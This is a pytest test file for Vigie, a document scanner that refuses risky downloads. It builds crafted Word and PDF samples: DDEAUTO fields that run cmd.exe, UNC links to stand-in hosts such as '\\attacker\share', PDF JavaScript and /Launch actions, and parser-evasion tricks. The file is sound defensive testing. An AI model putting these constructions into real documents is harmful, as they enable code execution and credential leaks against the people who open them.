            + r'<w:r><w:instrText> "C:\\Windows\\System32\\cmd.exe" </w:instrText></w:r>'
            + '<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        ),
        "whose type another field writes",
    ),
    "unc-link.docx": (
        _word(_field(r' HYPERLINK "\\\\attacker\\share\\x.docx" ')),
        "a hyperlink field to",
    ),
    "updates.docx": (_word("", **{"word/settings.xml": _settings("true")}), "updateFields"),
    "chunk.docx": (
        _document(
            {"word/_rels/document.xml.rels": _rels((REL + "aFChunk", "chunk.htm", ""))},
            {"word/chunk.htm": "<img src=file://attacker/x.png>"},
        ),
        "uses aFChunk",
    ),
    "hex-case.pdf": (_pdf(b"<< /Names << /#4a#61vaScript 2 0 R >> >>"), "/JavaScript"),
    # Vigie does not read past a comment after /JS or /AA.
    "commented.pdf": (_pdf(CATALOG, b"<< /S /Foo /JS %c\n(app.alert(1)) >>"), "/JS"),
}


MC = "http://schemas.openxmlformats.org/markup-compatibility/2006"
BEGIN = '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
SEPARATE = '<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
END = '<w:r><w:fldChar w:fldCharType="end"/></w:r>'


def _instruction(text: str) -> str:
    return f'<w:r><w:instrText xml:space="preserve">{text}</w:instrText></w:r>'


def _ignorable(body: str) -> bytes:
    """A document whose root lets Word leave out the namespace x (mc:Ignorable)."""
    xml = (
        f'<w:document xmlns:w="{WORD}" xmlns:mc="{MC}" xmlns:x="urn:x" mc:Ignorable="x">'
        f"<w:body><w:p>{body}</w:p></w:body></w:document>"
    )
    return _document({}, {"word/document.xml": xml})


def _alternate(choice: str, fallback: str) -> str:
    return (
        f'<mc:AlternateContent xmlns:mc="{MC}"><mc:Choice Requires="x">{choice}</mc:Choice>'
        f"<mc:Fallback>{fallback}</mc:Fallback></mc:AlternateContent>"
    )


DDEAUTO = r'DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc"'
TEXT_BOX = (
    f"<w:txbxContent><w:p>{BEGIN}{_instruction(' PAGE ')}{SEPARATE}{END}</w:p></w:txbxContent>"
)
HIDDEN_FIELDS = {
    # Markup Word leaves out (mc:Ignorable) or a branch it does not take ends the field
    # before Vigie reads its type.
    "ignorable mark": (
        _ignorable(
            BEGIN
            + '<w:r><x:fldChar x:fldCharType="separate"/></w:r>'
            + _instruction(DDEAUTO)
            + SEPARATE
            + END
        ),
        "outside Word's namespace",
    ),
    "two types": (
        _ignorable(
            '<w:r><w:fldChar x:fldCharType="end" w:fldCharType="begin"/></w:r>'
            + _instruction(DDEAUTO)
            + SEPARATE
            + END
        ),
        "holds the field DDEAUTO",
    ),
    "two instructions": (
        _ignorable(f'<w:fldSimple x:instr="PAGE" w:instr="{DDEAUTO.replace(chr(34), "&quot;")}"/>'),
        "holds the field DDEAUTO",
    ),
    "two values": (
        _document(
            {},
            {
                "word/settings.xml": f'<w:settings xmlns:w="{WORD}" xmlns:x="urn:x">'
                '<w:updateFields x:val="false" w:val="true"/></w:settings>'
            },
        ),
        "updateFields",
    ),
    "a branch ends it": (
        _ignorable(
            BEGIN
            + _instruction(" PAGE ")
            + _alternate(SEPARATE, "")
            + _instruction(DDEAUTO)
            + SEPARATE
            + END
        ),
        "ends a field in content Word may leave out",
    ),
    "a branch begins it": (
        _ignorable(_alternate(BEGIN, "") + _instruction(DDEAUTO) + SEPARATE + END),
        "begins in content Word may leave out",
    ),
    # Word puts the result of a field inside an instruction before reading it.
    "type written by a field": (
        _word(
            BEGIN
            + _instruction(" DD")
            + BEGIN
            + _instruction(" QUOTE 69 ")
            + SEPARATE
            + END
            + _instruction(r"AUTO c:\\x ")
            + SEPARATE
            + END
        ),
        "whose type another field writes",
    ),
    "target written by a field": (
        _word(
            BEGIN
            + _instruction(" HYPERLINK ")
            + BEGIN
            + _instruction(r' QUOTE "\\\\evil\\share\\x" ')
            + SEPARATE
            + END
            + SEPARATE
            + END
        ),
        "whose target another field writes",
    ),
    "a place, then a field": (
        _word(
            BEGIN
            + _instruction(r' HYPERLINK \l "bm" ')
            + BEGIN
            + _instruction(" QUOTE 1 ")
            + SEPARATE
            + END
            + SEPARATE
            + END
        ),
        "whose target another field writes",
    ),
    # The type ends at any character that is not a letter, and may be quoted.
    "glued quote": (_word(_simple(r"INCLUDEPICTURE&quot;\\evil\s\x.png&quot;")), "INCLUDEPICTURE"),
    "glued backslash": (_word(_simple(r"DDEAUTO\c:\x")), "DDEAUTO"),
    "quoted type": (_word(_simple("&quot;DDEAUTO&quot; c:")), "DDEAUTO"),
    "RD": (_word(_simple(r" RD &quot;\\\\evil\\share\\toc.docx&quot; ")), "holds the field RD"),
    "unquoted share": (_word(_field(r" HYPERLINK \\evil\share\x ")), "a hyperlink field to"),
    # The main part where [Content_Types].xml and the relationships put it, named .bin.
    "named otherwise": (
        _zip_of(
            {
                "[Content_Types].xml": '<Types xmlns="http://schemas.openxmlformats.org/'
                'package/2006/content-types"><Override PartName="/word/main.bin" ContentType='
                '"application/vnd.openxmlformats-officedocument.wordprocessingml.document.'
                'main+xml"/></Types>',
                "_rels/.rels": _rels((REL + "officeDocument", "word/main.bin", "")),
                "word/main.bin": f'<w:document xmlns:w="{WORD}"><w:body><w:p>'
                + _field(DDEAUTO)
                + "</w:p></w:body></w:document>",
            }
        ),
        "holds the field DDEAUTO",
    ),
    # An encoding where the names of elements do not show in the bytes.
    "UTF-7": (
        _document(
            {},
            {
                "word/document.xml": '<?xml version="1.0" encoding="UTF-7"?>'
                f'<w:document xmlns:w="{WORD}"/>'
            },
        ),
        "not in UTF-8 or UTF-16",
    ),
    # A part whose name is percent-encoded in the zip, as [Content_Types].xml names it.
    "encoded part name": (
        _zip_of(
            {
                "[Content_Types].xml": '<Types xmlns="http://schemas.openxmlformats.org/'
                'package/2006/content-types"><Override PartName="/word/d%C3%A9.bin" ContentType='
                '"application/vnd.openxmlformats-officedocument.wordprocessingml.document.'
                'main+xml"/></Types>',
                "_rels/.rels": _rels((REL + "officeDocument", "word/d%C3%A9.bin", "")),
                "word/d%C3%A9.bin": f'<w:document xmlns:w="{WORD}"><w:body><w:p>'
                + _field(r' INCLUDEPICTURE "\\\\attacker\\share\\x.png" \d ')
                + "</w:p></w:body></w:document>",
            }
        ),
        "holds the field INCLUDEPICTURE",
    ),
    # instr without Word's prefix: Word's attribute is missing, so the field is refused.
    "unprefixed instruction": (
        _word(
            '<w:fldSimple instr=" INCLUDEPICTURE &quot;x.png&quot; ">'
            "<w:r><w:t>x</w:t></w:r></w:fldSimple>"
        ),
        "a fldSimple whose instruction is not in Word's namespace",
    ),
    "unknown mark": (
        _word('<w:r><w:fldChar w:fldCharType="beginning"/></w:r>' + _instruction(DDEAUTO)),
        "a field mark of no known type",
    ),
}
KEPT_FIELDS = {
    # A page number in a text box, in both branches of an mc:AlternateContent.
    "text box": _ignorable(_alternate(TEXT_BOX, TEXT_BOX)),
    "conditional": _word(
        BEGIN
        + _instruction(" IF ")
        + BEGIN
        + _instruction(" MERGEFIELD a ")
        + SEPARATE
        + END
        + _instruction(' = 1 "x" "y" ')
        + SEPARATE
        + END
    ),
    "marks in capitals": _word(
        '<w:r><w:fldChar w:fldCharType=" BEGIN"/></w:r>' + _instruction(" PAGE ") + END
    ),
}


@pytest.mark.parametrize("case", sorted(HIDDEN_FIELDS))
def test_a_field_hidden_from_a_reading_of_its_text_is_refused(case):
    data, message = HIDDEN_FIELDS[case]
    with pytest.raises(downloads.DownloadError, match=re.escape(message)):
        downloads.check_fields(data, "x.docx")


@pytest.mark.parametrize("case", sorted(KEPT_FIELDS))
def test_fields_in_alternate_content_and_nested_fields_are_kept(case):
    downloads.check_fields(KEPT_FIELDS[case], "x.docx")


def test_reading_the_fields_of_a_document_takes_time_in_proportion_to_its_size():
    """Fields nested in an instruction written in many pieces are read in one pass."""
    import time

    body = (
        BEGIN
        + _instruction(" IF ")
        + "<w:r><w:instrText>"
        + "&#88;" * 12_000
        + "</w:instrText></w:r>"
        + (BEGIN + _instruction(" PAGE ") + SEPARATE + END) * 30_000
        + SEPARATE
        + END
    )
    xml = f'<w:document xmlns:w="{WORD}"><w:body><w:p>{body}</w:p></w:body></w:document>'
    stored = _zip_of(
        {"[Content_Types].xml": "<Types/>", "word/document.xml": xml}, zipfile.ZIP_STORED
    )
    started = time.perf_counter()
    downloads.check_fields(stored, "x.docx")
    assert time.perf_counter() - started < 5


def _escaped(data: bytes) -> bytes:
    """``data`` written in a PDF literal string."""
    return re.sub(rb"([()\\])", rb"\\\1", data)


HIDDEN_PDF = {
    # A string holds the word stream and data: the object stream is the one after >>.
    "decoy": _pdf(
        CATALOG,
        b"<< /Type /ObjStm /D (stream\n" + _escaped(zlib.compress(b"1 0 ")) + b") /N 1 /First 4"
        b" /Filter /FlateDecode >>stream\n"
        + zlib.compress(b"1 0 << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>")
        + b"\nendstream",
    ),
    # No /Type /ObjStm: /N and /First make it an object stream all the same.
    "untyped": _pdf(
        CATALOG,
        _object_stream(b"<< /S /Launch /F (calc.exe) >>").replace(b"/Type /ObjStm ", b""),
    ),
    "nul": _pdf(b"<< /Type /Catalog /Names << /JavaScript#00 2 0 R >> >>"),
    "signed": _pdf(b"<< /Type /Catalog /AA +5 0 R >>"),
    "remote": _pdf(CATALOG, b"<< /S /GoToR /F (\\\\\\\\evil\\\\share\\\\x.pdf) >>"),
    "file link": _pdf(CATALOG, b"<< /S /URI /URI (file://evil/share/x) >>"),
    "hex link": _pdf(CATALOG, b"<< /S /URI /URI <66696C653A2F2F6576696C2F78> >>"),
    "linked link": _pdf(CATALOG, b"<< /S /URI /URI 4 0 R >>"),
    "swallowing string": _pdf(CATALOG, b"<< /T (a\nendobj\n3 0 obj) >>"),
    "swallowing comment": _pdf(CATALOG, b"%endstream endobj\n<< /T (x) >>"),
}
HIDDEN_PDF_MESSAGES = {
    # The string in its dictionary is refused before the stream is read.
    "decoy": "not read through one Flate filter alone",
    "untyped": "/Launch",
    "nul": "/JavaScript",
    "signed": "/AA",
    "remote": "/GoToR",
    "file link": "links to 'file://evil/share/x'",
    "hex link": "links to 'file://evil/x'",
    "linked link": "a value Vigie cannot read",
    "swallowing string": "a string holds endobj or endstream",
    "swallowing comment": "a comment holds endobj or endstream",
}


def _hidden_object_stream(
    decoy: bytes, keyword: bytes = b"stream\n", ascii_hex: bool = False
) -> bytes:
    """A valid PDF whose catalog, in an object stream read through an xref stream, opens
    a script, after the object ``decoy``: byte for byte the trapped files of the third
    review (name_decoy.pdf, name_dot_decoy.pdf, space_eol.pdf). With ``ascii_hex``, the
    objects are written in hex digits before they are compressed, as the filters
    [/FlateDecode /ASCIIHexDecode] read them back."""
    inside = {
        1: b"<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
        4: b"<< /S /JavaScript /JS (app.alert(1)) >>",
    }
    header = body = b""
    for number, content in inside.items():
        header += b"%d %d " % (number, len(body))
        body += content + b"\n"
    objects = header + body
    if ascii_hex:
        objects = objects.hex(" ").encode() + b">"
    packed = zlib.compress(objects, 9)
    filters = b"[/FlateDecode /ASCIIHexDecode]" if ascii_hex else b"/FlateDecode"
    out = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    offsets: dict[int, int] = {}

    def add(number: int, content: bytes) -> None:
        offsets[number] = len(out)
        out.extend(b"%d 0 obj\n" % number + content + b"\nendobj\n")

    add(2, b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    add(3, b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>")
    add(5, decoy)
    add(
        6,
        b"<< /Type /ObjStm /N %d /First %d /Filter %s /Length %d >>\n"
        % (len(inside), len(header), filters, len(packed))
        + keyword
        + packed
        + b"\nendstream",
    )
    rows = []
    for number in range(8):
        if number == 0:
            rows.append((0, 0, 65535))
        elif number in inside:
            rows.append((2, 6, list(inside).index(number)))
        elif number == 7:
            rows.append((1, len(out), 0))
        else:
            rows.append((1, offsets[number], 0))
    xref = zlib.compress(b"".join(struct.pack(">BIH", *row) for row in rows))
    at = len(out)
    out.extend(
        b"7 0 obj\n<< /Type /XRef /Size 8 /W [1 4 2] /Root 1 0 R /Filter /FlateDecode "
        b"/Length %d >>\nstream\n"
        % len(xref)
        + xref
        + b"\nendstream\nendobj\nstartxref\n%d\n%%%%EOF\n" % at
    )
    return bytes(out)


HIDDEN_PDF |= {
    # A name or a number that ends with "stream" is not the keyword.
    "name decoy": _hidden_object_stream(b"[/stream\n]"),
    "name dot decoy": _hidden_object_stream(b"[/a.stream\n]"),
    "number decoy": _hidden_object_stream(b"[1.stream\n]"),
    # Readers take spaces between the keyword and its end of line.
    "space before the end of line": _hidden_object_stream(b"[/Foo]", b"stream \n"),
    # A hex string runs to >, past what is not a hex digit.
    "hex string with (": _hidden_object_stream(b"[<0(>]"),
    "hex string with %": _hidden_object_stream(b"[<0%>]"),
    "thread": _pdf(CATALOG, b"<< /S /Thread /D 0 /F (\\\\\\\\host\\\\x.pdf) >>"),
    "object stream nowhere": _pdf(CATALOG, b"<< /T (/ObjStm) >>"),
    # A second filter after Flate leaves hex digits, where no name shows: readers act on
    # what ASCIIHexDecode gives back (the fourth review: flate_hex_min.pdf).
    "flate then hex": _hidden_object_stream(b"[/Foo]", ascii_hex=True),
}
HIDDEN_PDF_MESSAGES |= {
    "name decoy": "/OpenAction",
    "name dot decoy": "/OpenAction",
    "number decoy": "/OpenAction",
    "space before the end of line": "/OpenAction",
    "hex string with (": "/OpenAction",
    "hex string with %": "/OpenAction",
    "thread": "a thread action",
    "object stream nowhere": "an object stream Vigie did not find",
    "flate then hex": "not read through one Flate filter alone",
}


@pytest.mark.parametrize(
    "dictionary",
    [
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [/FlateDecode /ASCIIHexDecode] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [/Fl /AHx] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter /FlateDecode /Filter /AHx >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter 5 0 R >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Fil#74er /ASCIIHexDecode >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter /FlateDecode /DecodeParms << /Predictor 12 >> >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter /Fl /DP << /Predictor 2 >> >>",
        b"<< /Type /ObjStm /N 2 /First 9 >>",
        # The fourth review: what a loose reading of the array would misplace.
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [/FlateDecode %]\n/ASCIIHexDecode] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [/FlateDecode (]) /ASCIIHexDecode] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [/FlateDecode [] /ASCIIHexDecode] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [/FlateDecode <]> /ASCIIHexDecode] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [/FlateDecode null /ASCIIHexDecode] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [/FlateDecode 7 0 R] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [7 0 R] >>",
        # /F is the short name of /Filter for readers that take it.
        b"<< /Type /ObjStm /N 2 /First 9 /Filter /FlateDecode /F [/FlateDecode /AHx] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /F [/FlateDecode /AHx] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /X /Filter /Filter /FlateDecode >>",
        b"<< /Type /ObjStm /N 2 /First 9 % /Filter /AHx\n/Filter /FlateDecode >>",
        b"<< /Type /XObject /N 2 /First 9 /Filter /FlateDecode >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter /FlateDecode /Foo 1 >>",
    ],
)
def test_an_object_stream_is_read_only_through_one_flate_filter(dictionary):
    with pytest.raises(downloads.DownloadError, match="one Flate filter alone"):
        downloads._one_flate(dictionary, "x.pdf")


@pytest.mark.parametrize(
    "dictionary",
    [
        b"<< /Type /ObjStm /N 2 /First 9 /Filter /FlateDecode /Length 40 >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter [/FlateDecode] >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter /Fl >>",
        b"<< /Type /ObjStm /N 2 /First 9 /Filter /Fl#61teDecode >>",
        b"<</Type/ObjStm/N 2/First 9/Filter/FlateDecode/Length 7 0 R/Extends 3 0 R/DL 12>>",
        b"<< /N 2 /First 9 /Filter [ /Fl ] /Length 40 >>",
    ],
)
def test_an_object_stream_with_one_flate_filter_is_read(dictionary):
    downloads._one_flate(dictionary, "x.pdf")


def test_the_object_stream_of_the_trapped_pdfs_is_read_without_a_decoy():
    """The control of the third review: the same file with an ordinary object 5."""
    with pytest.raises(downloads.DownloadError, match="/OpenAction"):
        downloads.check_pdf(_hidden_object_stream(b"[/Foo]"), "x.pdf")


def test_a_stream_keyword_with_no_end_of_line_is_refused():
    with pytest.raises(downloads.DownloadError, match="not followed by an end of line"):
        downloads.check_pdf(_hidden_object_stream(b"[/Foo]", b"stream % x\n"), "x.pdf")


def test_an_article_thread_is_kept():
    downloads.check_pdf(_pdf(CATALOG, b"<< /Type /Thread /F 3 0 R /I << /Title (x) >> >>"), "x.pdf")


@pytest.mark.parametrize("case", sorted(HIDDEN_PDF))
def test_a_pdf_that_hides_what_it_does_is_refused(case):
    with pytest.raises(downloads.DownloadError, match=re.escape(HIDDEN_PDF_MESSAGES[case])):
        downloads.check_pdf(HIDDEN_PDF[case], "x.pdf")


def test_a_pdf_that_links_to_web_pages_is_kept():
    data = _pdf(
        b"<< /Type /Catalog /URI << /Base (https://example.com/) >> >>",
        b"<< /S /URI /URI (https://example.com/a\\(b\\)) >>",
        b"<< /S /URI /URI <6D61696C746F3A6140622E6578616D706C65> >>",  # mailto:a@b.example
        b"<< /Title (Mainstream and upstream) >>",
    )
    downloads.check_pdf(data, "x.pdf")


def _pack_with(pack_dir: Path, files: dict[str, bytes], listed: list[str]) -> None:
    for name, content in files.items():
        (pack_dir / "downloads" / name).write_bytes(content)
    data = manifest(pack_dir)
    data["downloads"] = [{"title": "File", "file": f"downloads/{name}"} for name in listed]
    write_manifest(pack_dir, data)


def test_a_download_listed_again_is_checked_once(pack_dir, monkeypatch):
    """However many times a file is listed, under any name, its bytes are checked once."""
    calls = []
    original = downloads.check_pdf
    monkeypatch.setattr(
        downloads, "check_pdf", lambda *args: calls.append(args[1]) or original(*args)
    )
    pdf = GOOD_DOWNLOADS["packed.pdf"]
    _pack_with(pack_dir, {"a.pdf": pdf, "b.pdf": pdf}, ["a.pdf"] * 5 + ["b.pdf"] * 5)
    assert len(load_pack(pack_dir).downloads) == 10
    assert calls == ["downloads/a.pdf"]


def test_the_pdfs_of_a_pack_share_one_budget(pack_dir, monkeypatch):
    """The object streams of all the PDFs of a pack expand to MAX_PDF_INFLATED at most."""
    monkeypatch.setattr(downloads, "MAX_PDF_INFLATED", 1024 * 1024)
    one = _pdf(CATALOG, _object_stream(b"<< /Fill (" + b"a" * 600_000 + b") >>"))
    two = _pdf(CATALOG, _object_stream(b"<< /Fill (" + b"b" * 600_000 + b") >>"))
    _pack_with(pack_dir, {"one.pdf": one, "two.pdf": two}, ["one.pdf"])
    assert load_pack(pack_dir).downloads
    _pack_with(pack_dir, {}, ["one.pdf", "two.pdf"])
    with pytest.raises(PackError, match="the object streams of the PDFs of the pack expand"):
        load_pack(pack_dir)


def test_the_documents_of_a_pack_share_one_budget_of_xml(pack_dir, monkeypatch):
    """The XML parts of all the documents of a pack are read up to MAX_DOCUMENT_XML."""
    monkeypatch.setattr(downloads, "MAX_DOCUMENT_XML", 1024 * 1024)
    text = "<w:r><w:t>" + "a" * 600_000 + "</w:t></w:r>"
    _pack_with(pack_dir, {"one.docx": _word(text), "two.docx": _word(text + " ")}, ["one.docx"])
    assert load_pack(pack_dir).downloads
    _pack_with(pack_dir, {}, ["one.docx", "two.docx"])
    with pytest.raises(PackError, match="the XML of the documents of the pack expands"):
        load_pack(pack_dir)


def test_reading_a_pdf_takes_time_in_proportion_to_its_size():
    """A slash, a name begun or /ObjStm repeated millions of times is read in one pass:
    the regular expression engine looks for the names, no search starts again behind."""
    import time

    hostile = {
        "slashes": _pdf(CATALOG, _object_stream(b"/" * (24 << 20))),
        "begun": _pdf(CATALOG, _object_stream(b"/J#4" * (2 << 20))),
        "streams": b"%PDF-1.7\n"
        + b"/ObjStm " * (1 << 18)
        + b"stream\n"
        + zlib.compress(b"1 0 ")
        + b"\nendstream",
        # Object streams that inflate, with no endstream after them.
        "ends": b"%PDF-1.7\n" + (b"/ObjStm stream\n" + zlib.compress(b"1 0 ") + b" " * 1000) * 9000,
    }
    for name, data in hostile.items():
        started = time.perf_counter()
        with contextlib.suppress(downloads.DownloadError):
            downloads.check_pdf(data, name)
        assert time.perf_counter() - started < 5, name


@pytest.mark.parametrize("name", sorted(GOOD_DOWNLOADS))
def test_a_download_that_only_shows_itself_is_kept(pack_dir, name):
    (pack_dir / "downloads" / name).write_bytes(GOOD_DOWNLOADS[name])
    data = manifest(pack_dir)
    data["downloads"] = [{"title": "File", "file": f"downloads/{name}"}]
    write_manifest(pack_dir, data)
    assert load_pack(pack_dir).downloads[0].data == GOOD_DOWNLOADS[name]


@pytest.mark.parametrize("name", sorted(BAD_DOWNLOADS))
def test_a_download_that_could_act_is_refused_by_pack_check(pack_dir, capsys, name):
    content, message = BAD_DOWNLOADS[name]
    (pack_dir / "downloads" / name).write_bytes(content)
    data = manifest(pack_dir)
    data["downloads"] = [{"title": "File", "file": f"downloads/{name}"}]
    write_manifest(pack_dir, data)
    with pytest.raises(PackError, match=re.escape(message)):
        load_pack(pack_dir)
    assert run("pack", "check", "--strict", str(pack_dir)) == 1
    assert message in capsys.readouterr().err


@pytest.mark.parametrize(
    "name", ["x\u202egnp.md", "guide\u200b.md", "r\u00e9sum\u00e9.md", "a;b.md"]
)
def test_a_download_name_shows_as_it_is(pack_dir, name):
    """``x\u202egnp.md`` shows as ``xdm.png``: a download's name is plain letters and digits."""
    (pack_dir / "downloads" / name).write_text("text", encoding="utf-8")
    data = manifest(pack_dir)
    data["downloads"] = [{"title": "File", "file": f"downloads/{name}"}]
    write_manifest(pack_dir, data)
    with pytest.raises(PackError, match="the name of a download is letters, digits"):
        load_pack(pack_dir)


def test_the_texts_of_a_pack_reach_the_terminal_as_text(pack_dir, tmp_path, capsys, monkeypatch):
    """A pack's name, description, theme name, file names and the errors and warnings that
    quote them are printed with printable(): an escape sequence or a character that
    reorders the text shows as what it is, and does nothing."""
    data = manifest(pack_dir)
    data.update(name="Acme\x1b]0;pwned\x07", description="Text\u202eslaer")
    theme = json.loads((pack_dir / "theme" / "theme.json").read_text(encoding="utf-8"))
    theme["name"] = "t\x1b]0;pwned\x07"
    (pack_dir / "theme" / "theme.json").write_text(json.dumps(theme), encoding="utf-8")
    # A locale whose file name reorders the text, with a text left out: a warning names it.
    (pack_dir / "locales" / "x\u202ey.json").write_text(
        json.dumps({"assess.pack.preset_applied": "[applied]"}), encoding="utf-8"
    )
    data["locales"] = {"fr": "locales/fr.json", "xx": "locales/x\u202ey.json"}
    write_manifest(pack_dir, data)

    def shown(text: str) -> None:
        assert not re.search("[\x00-\x08\x0b-\x1f\x7f\u202e]", text), repr(text)
        assert "<U+202E>" in text

    assert run("pack", "check", str(pack_dir)) == 0
    out = capsys.readouterr().out
    shown(out)
    assert "\\x1b]0;pwned\\x07" in out
    output = tmp_path / "out"
    code = run(
        "assess", "--pack", str(pack_dir), "-o", str(output), "--no-open", "--format", "json"
    )
    assert code == 0
    shown(capsys.readouterr().err)
    # A pack that cannot be used: its error quotes the name of a file.
    data["theme"] = "theme/\u202emissing.json"
    write_manifest(pack_dir, data)
    assert run("pack", "check", str(pack_dir)) == 1
    shown(capsys.readouterr().err)
    monkeypatch.delenv("VIGIE_PACK", raising=False)
    monkeypatch.setenv("VIGIE_DATA_DIR", str(tmp_path / "data"))
    shutil.copytree(pack_dir, tmp_path / "data" / "pack")
    assert find_pack() is None
    shown(capsys.readouterr().err)


def _german(pack_dir: Path) -> None:
    """A pack written in German: its default language, with a few of Vigie's texts."""
    (pack_dir / "locales" / "de.json").write_text(
        json.dumps(
            {
                "_name": "Deutsch",
                "assess.md.statuses_title": "Was die Status bedeuten",
                "assess.md.answered": {
                    "one": "{n} von {total} Kontrollen beantwortet, Skala 0-{scale}.",
                    "other": "{n} von {total} Kontrollen beantwortet, Skala 0-{scale}.",
                },
                "pack.questionnaires.short-interview.title": "Kurzes Interview",
            }
        ),
        encoding="utf-8",
    )
    data = manifest(pack_dir)
    data["locales"] = {"fr": "locales/fr.json", "de": "locales/de.json"}
    data["default_locale"] = "de"
    write_manifest(pack_dir, data)


def test_the_markdown_summary_speaks_the_pack_language(pack_dir, tmp_path):
    _german(pack_dir)
    output = tmp_path / "out"
    args = ["--questionnaire", "short-interview", "--format", "md", "--no-open"]
    assert run("assess", "--pack", str(pack_dir), *args, "-o", str(output)) == 0
    summary = (output / "assessment.md").read_text(encoding="utf-8")
    assert summary.startswith("# Kurzes Interview\n")
    assert "## Was die Status bedeuten" in summary
    assert "von 12 Kontrollen beantwortet, Skala 0-5." in summary
    assert "\n## Trace\n" in summary  # what the pack leaves out, in Vigie's English
    assert run("assess", "--pack", str(pack_dir), *args, "--lang", "fr", "-o", str(output)) == 0
    french = (output / "assessment.md").read_text(encoding="utf-8")
    assert french.startswith("# Entretien court (exemple)\n")  # the pack's French title
    assert "\n## Ce que signifient les statuts\n" in french


def test_analyze_takes_a_language_the_pack_adds_for_any_format(pack_dir, tmp_path):
    from vigie.demo import DEMO_LOGS, DEMO_YEAR

    _german(pack_dir)
    output = tmp_path / "report"
    common = ["analyze", str(DEMO_LOGS), "--year", str(DEMO_YEAR), "--plain", "-o", str(output)]
    assert run(*common, "--pack", str(pack_dir), "--lang", "de", "--format", "md") == 0
    assert (output / "report.md").is_file()
    assert run(*common, "--lang", "de", "--format", "md") == 2  # without the pack, no German


def test_analyze_loads_a_pack_for_its_language_only_when_vigie_lacks_it(tmp_path, monkeypatch):
    """--lang fr is Vigie's own: a broken VIGIE_PACK does not stop a JSON report, and still
    stops a page, which takes the pack, and a language only a pack could add."""
    from vigie.demo import DEMO_LOGS, DEMO_YEAR

    broken = tmp_path / "broken"
    broken.mkdir()
    (broken / MANIFEST).write_text("{", encoding="utf-8")
    monkeypatch.setenv("VIGIE_PACK", str(broken))
    output = tmp_path / "report"
    common = ["analyze", str(DEMO_LOGS), "--year", str(DEMO_YEAR), "--plain", "-o", str(output)]
    assert run(*common, "--lang", "fr", "--format", "json") == 0
    assert run(*common, "--lang", "FR", "--format", "md") == 0
    assert (output / "report.json").is_file() and (output / "report.md").is_file()
    assert run(*common, "--lang", "fr", "--format", "html") == 2
    assert run(*common, "--lang", "de", "--format", "json") == 2


def test_no_references_keeps_them_out_of_the_page_too(pack_dir, tmp_path):
    """--no-references leaves the official mappings a library keeps out of the assessment,
    and out of the library the page applies to a questionnaire it imports."""
    with (pack_dir / "mappings" / "library.csv").open("a", encoding="utf-8") as handle:
        handle.write(
            ",Multi-factor authentication for remote access,M1036,validated,reference,"
            ",,CTID,counter,,,\n"
        )
    links = tmp_path / "links.csv"
    links.write_text("control,target,source\nC9,M1037,reference\n", encoding="utf-8")

    def library(*extra: str) -> list[dict]:
        output = tmp_path / "out"
        args = ["--questionnaire", "short-interview", "--links", str(links), "--no-open"]
        assert run("assess", "--pack", str(pack_dir), *args, *extra, "-o", str(output)) == 0
        html = (output / "assessment.html").read_text(encoding="utf-8")
        return json.loads(html.split('id="vigie-data">')[1].split("</script>")[0])["library"]

    assert {row["source"] for row in library()} == {"library", "reference"}
    assert {row["source"] for row in library("--no-references")} == {"library"}


def test_a_locale_is_checked_as_the_catalogs_are(pack_dir):
    """A pack's texts, by the keys of Vigie's catalogs: a text keeps the placeholders of its
    English, a count its two forms, markup only where the English has it, without
    attributes; an unknown key or a text that fails is left out, with a warning."""
    (pack_dir / "locales").mkdir(exist_ok=True)
    (pack_dir / "locales" / "xx.json").write_text(
        json.dumps(
            {
                "_comment": "ignored",
                "_name": "Lingua",
                "assess.undo": "[Undo]",
                "assess.pack.preset_applied": "[applied]",  # {preset} lost
                "assess.pack.controls": {"one": "[{n}]", "other": "[{n}s]"},
                "assess.toast.loaded": "[{n}]",  # a count given as one text
                "assess.method.controls_1_html": "<b onclick=x>[bold]</b>",
                "assess.pack.files": "<b>[files]</b>",  # markup where the English has none
                "no.such.key": "x",
                "assess.export.csv": "",  # left to translate
            }
        ),
        encoding="utf-8",
    )
    data = manifest(pack_dir)
    data["locales"] = {"xx": "locales/xx.json"}
    data["default_locale"] = "xx"
    write_manifest(pack_dir, data)
    pack = load_pack(pack_dir)
    assert pack.locales["xx"] == {
        "assess.undo": "[Undo]",
        "assess.pack.controls": {"one": "[{n}]", "other": "[{n}s]"},
    }
    assert pack.locale_names == {"xx": "Lingua"} and pack.lang == "xx"
    warned = " ".join(pack.warnings)
    for key in ("preset_applied", "toast.loaded", "controls_1_html", "pack.files"):
        assert key in warned, key
    assert "1 key(s) that neither Vigie's catalogs nor the pack have" in warned


def test_a_locale_gives_the_pack_s_own_texts_in_its_language(pack_dir):
    """The manifest's own texts are in its default language, and stand for the others;
    a locale gives them in its language by their pack.* keys, checked as the others."""
    from vigie.i18n import Texts
    from vigie.packs import texts_of

    pack = load_pack(pack_dir)
    own = pack.own_texts()
    assert own["pack.name"] == "Example pack"
    assert own["pack.presets.ai-attacks.title"] == "Resilience to attacks augmented by AI"
    assert own["pack.questionnaires.short-interview.title"] == "Short interview (example)"
    assert own["pack.downloads.1.title"] == "Interview guide"
